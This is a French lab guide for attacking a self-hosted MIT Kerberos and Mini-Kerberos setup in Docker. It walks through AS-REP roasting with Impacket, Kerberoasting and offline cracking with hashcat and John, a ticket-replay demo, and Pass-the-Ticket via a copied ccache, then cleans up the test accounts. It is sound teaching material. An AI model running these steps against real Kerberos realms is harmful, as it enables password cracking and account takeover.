# TP attaques Kerberos — organisation réelle de Debian

Ce guide utilise **`/home/mzozor/kerberos-lab/`** pour MIT Kerberos et **`/home/mzozor/Implementation-kerberos/`** pour Mini-Kerberos, **seulement si ce dernier dossier contient bien `crypto.py`, `server.py`, `config.py` et `docker-compose.yml`**.

## 0. Installation des fichiers

L'archive `TP_Kerberos_dossiers_reels.zip` contient les deux arborescences `Implementation-kerberos/` et `kerberos-lab/`.

```bash
cd ~
unzip -o /chemin/vers/TP_Kerberos_dossiers_reels.zip -d ~
```

Pour retrouver le mini-projet réel :

```bash
for d in ~/Implementation-kerberos ~/mdp_kerberos_lab; do
  if [ -f "$d/crypto.py" ] && [ -f "$d/server.py" ] && [ -f "$d/docker-compose.yml" ]; then
    echo "Mini-Kerberos trouve : $d"
  fi
done
```

Si le Mini-Kerberos est dans `~/mdp_kerberos_lab`, déplacer seulement `mini_roast_lab.py`, `demo_vulnerabilites.py`, `mots-lab.txt` de `~/Implementation-kerberos/` vers le bon dossier. Les fichiers de `~/kerberos-lab/` ne doivent **pas** être déplacés.

## 1. Installer les outils sur l'hôte Debian

```bash
sudo apt update
sudo apt install -y unzip git python3 python3-pip build-essential libssl-dev zlib1g-dev libgmp-dev libbz2-dev hashcat pocl-opencl-icd
hashcat -I
```

John Jumbo :

```bash
mkdir -p ~/outils-kerberos
cd ~/outils-kerberos
git clone --depth 1 --branch bleeding-jumbo https://github.com/openwall/john.git
cd john/src
./configure
make -j"$(nproc)"
~/outils-kerberos/john/run/john --list=formats | grep -i krb5asrep
```

## 2. Mini-Kerberos : dictionnaire hors ligne

Depuis le dossier qui contient `crypto.py` :

```bash
cd ~/Implementation-kerberos
sudo docker compose up -d --build server
sudo docker compose build client
sudo docker compose run --rm client python mini_roast_lab.py --url http://server:8000 --wordlist mots-lab.txt
```

Si le mini-projet est en fait dans `~/mdp_kerberos_lab`, utiliser ce chemin à la place. Résultats visés : `alice-password` et `files-secret`.

## 3. Mini-Kerberos : rejeu après perte du cache

```bash
cd ~/Implementation-kerberos
sudo docker compose run --rm --no-deps client python demo_vulnerabilites.py
```

Le test simule la création d'une nouvelle instance `FileService` en réutilisant un ticket et un authenticator précédemment acceptés. Il ne redémarre pas Docker.

## 4. Préparer le conteneur d'audit de MIT Kerberos

```bash
cd ~/kerberos-lab
ls compose.yaml audit/Dockerfile audit/fix_asrep_aes.py audit/get_tgs_hash.py
sudo docker build -t kerberos-audit:lab ./audit
sudo docker compose ps
```

Aucun changement de `~/kerberos-lab/compose.yaml` n'est nécessaire. Le conteneur d'audit temporaire accède au KDC via le réseau `mit-kerberos-lab_labnet`.

## 5. AS-REP Roasting — compte de test

```bash
cd ~/kerberos-lab
sudo docker compose exec kdc kadmin.local -q 'addprinc asrep-demo'
```

Mot de passe à saisir : `Kerberos2026!`.

```bash
sudo docker compose exec kdc kadmin.local -q 'modprinc -requires_preauth asrep-demo'
sudo docker compose exec kdc kadmin.local -q 'getprinc asrep-demo'
printf 'asrep-demo
' > audit/out/users.txt
sudo docker run --rm --network mit-kerberos-lab_labnet -v "$PWD/audit/out:/work" kerberos-audit:lab GetNPUsers.py LAB.TEST/ -no-pass -usersfile /work/users.txt -dc-ip kdc.lab.test -format hashcat -outputfile /work/asrep.raw
```

Vérifier le fichier `audit/out/asrep.raw` avant conversion :

```bash
sudo docker run --rm --network none -v "$PWD/audit/out:/work" kerberos-audit:lab python /opt/audit/fix_asrep_aes.py /work/asrep.raw /work/asrep.john
~/outils-kerberos/john/run/john --format=krb5asrep --wordlist=audit/out/mots-lab.txt audit/out/asrep.john
~/outils-kerberos/john/run/john --show --format=krb5asrep audit/out/asrep.john
```

Il s'agit d'un test AES : les formats et l'extraction doivent être compatibles avec ta version d'Impacket et de John. L'exécution de ces commandes sur ton KDC n'a pas été vérifiée ici.

Remise en état :

```bash
sudo docker compose exec kdc kadmin.local -q 'modprinc +requires_preauth asrep-demo'
```

## 6. Kerberoasting — service de test

```bash
cd ~/kerberos-lab
sudo docker compose exec kdc kadmin.local -q 'addprinc roast/weak.lab.test'
```

Mot de passe : `Roast2026!`.

```bash
sudo docker compose exec client kinit alice@LAB.TEST
sudo docker compose exec client kvno roast/weak.lab.test@LAB.TEST
sudo docker compose exec client klist -e
sudo docker compose cp client:/tmp/krb5cc_client ./audit/out/roast.ccache
sudo docker run --rm --network none -v "$PWD/audit/out:/work" kerberos-audit:lab python /opt/audit/get_tgs_hash.py /work/roast.ccache roast/weak.lab.test@LAB.TEST /work/roast.hash
```

Pour **AES256 / etype 18**, avec Hashcat :

```bash
hashcat -D 1 -m 19700 -a 0 audit/out/roast.hash audit/out/mots-lab.txt --potfile-path "$PWD/audit/out/hashcat-lab.pot"
hashcat -m 19700 --show audit/out/roast.hash --potfile-path "$PWD/audit/out/hashcat-lab.pot"
```

Si le script détecte **AES128 / etype 17**, remplacer `19700` par `19600`. Sur certaines configurations WSL, Hashcat n'a pas de périphérique OpenCL utilisable. Le script d'extraction suppose le sel MIT `normal` ; ses résultats restent à confirmer sur le KDC réel.

## 7. Pass-the-Ticket — réutilisation locale d'un ccache

```bash
cd ~/kerberos-lab
sudo env REQUIRE_MTLS=0 TLS_CLIENT_CERT=0 docker compose up -d --force-recreate app client
sudo docker compose exec client kdestroy || true
sudo docker compose exec client kinit alice@LAB.TEST
sudo docker compose exec client python3 client.py
sudo docker compose exec client sh -c 'cp /tmp/krb5cc_client /tmp/demo_ptt.ccache && chmod 600 /tmp/demo_ptt.ccache'
sudo docker compose exec client kdestroy
sudo docker compose exec client python3 client.py  # échec attendu : pas de ticket
sudo docker compose exec -e KRB5CCNAME=FILE:/tmp/demo_ptt.ccache client python3 client.py  # succès attendu
```

Cette démonstration ne casse pas de mot de passe. Elle montre le risque d'un cache Kerberos réutilisable.

## 8. Nettoyage des comptes de test

```bash
cd ~/kerberos-lab
sudo docker compose exec kdc kadmin.local -q 'modprinc +requires_preauth asrep-demo'
sudo docker compose exec kdc kadmin.local -q 'delprinc -force asrep-demo'
sudo docker compose exec kdc kadmin.local -q 'delprinc -force roast/weak.lab.test'
sudo docker compose exec client rm -f /tmp/demo_ptt.ccache
sudo docker compose exec client kdestroy || true
sudo rm -f audit/out/asrep.raw audit/out/asrep.john audit/out/users.txt audit/out/roast.ccache audit/out/roast.hash audit/out/hashcat-lab.pot
```

Ne pas lancer `docker compose down -v` : le volume `kdc-db` contient ta base Kerberos.

## 9. Résumé des chemins

- `~/kerberos-lab/compose.yaml` : **ne pas modifier** pour ce TP.
- `~/kerberos-lab/audit/Dockerfile` : image Impacket, construite avec `docker build`.
- `~/kerberos-lab/audit/fix_asrep_aes.py` : convertisseur AS-REP AES.
- `~/kerberos-lab/audit/get_tgs_hash.py` : extracteur TGS depuis un ccache.
- `~/kerberos-lab/audit/out/` : données de test non versionnées.
- `~/Implementation-kerberos/mini_roast_lab.py` : cassage de secrets du Mini-Kerberos uniquement (si c'est le bon dossier).
- `~/Implementation-kerberos/demo_vulnerabilites.py` : tests sur la logique Mini-Kerberos uniquement.
